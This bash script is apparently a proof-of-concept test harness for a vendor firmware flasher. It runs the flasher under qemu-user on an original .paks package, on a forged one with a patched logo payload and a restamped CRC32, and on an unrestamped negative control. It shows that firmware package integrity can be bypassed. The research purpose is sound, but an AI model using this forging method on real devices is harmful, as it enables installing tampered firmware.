#!/usr/bin/env bash
# Level 2 (qemu-user) check: run the UNMODIFIED vendor flasher /mnt/app/update on
#   1. the original vendor .paks,
#   2. a forged .paks (payload byte patched, CRC32 restamped with poc/paks_tool.py),
#   3. the same byte patch WITHOUT restamping (negative control).
# Usage: run_l2.sh <rootfs_with_mnt_app> <work_dir>
# qemu-arm -L <rootfs_with_mnt_app>: every absolute path the vendor binary opens
# (/proc/mtd, /dev/mtd*, /mnt/app/version.json, /bin/sh ...) resolves INSIDE that
# extraction.  PATH is overwritten with -E PATH=/no-such-dir: the vendor flasher ends
# with system("reboot"), and with the inherited host PATH qemu-user fell through to the
# NATIVE host /usr/sbin/reboot (systemd, refused by polkit).  With this PATH the guest
# shell finds no reboot at all ("reboot: not found") and nothing host-native runs.
set -u
R=$1; W=$2
PAKS=$W/zip/NVS4.473_26021144.paks
HERE=$(cd "$(dirname "$0")" && pwd)
PY=python3
mkdir -p "$W/poc" "$R/mnt/tmp"
# 1) forge: logo payload +0x26: "Exif" -> "PWND" (JPEG inside the GLOR container)
$PY -I "$HERE/../paks_tool.py" forge "$PAKS" "$W/poc/forged.paks" --patch logo=0x26:50574e44
# negative control: same byte patch, stored CRC32 left untouched
$PY -I - "$PAKS" "$W/poc/tampered.paks" <<'EOF'
import sys
b = bytearray(open(sys.argv[1], 'rb').read())
off = 0x22eb688 + 0x58 + 0x26          # logo record + image header + 0x26
assert b[off:off+4] == b'Exif', b[off:off+4]
b[off:off+4] = b'PWND'
open(sys.argv[2], 'wb').write(b)
print('tampered.paks written (logo Exif->PWND, CRC NOT restamped)')
EOF
run() {
  echo "\$ update 0 $(basename "$1") all 0 0"
  timeout 180 /usr/bin/qemu-arm -L "$R" -E LD_LIBRARY_PATH=/mnt/app -E PATH=/no-such-dir \
        "$R/mnt/app/update" 0 "$1" all 0 0 2>&1
  echo "[exit status: $?]"
}
echo "=== [1] original vendor pak"
run "$PAKS"
echo; echo "=== [2] forged pak (patched payload, CRC32 restamped)"
run "$W/poc/forged.paks"
echo; echo "=== [3] tampered pak, CRC32 NOT restamped (negative control)"
run "$W/poc/tampered.paks"
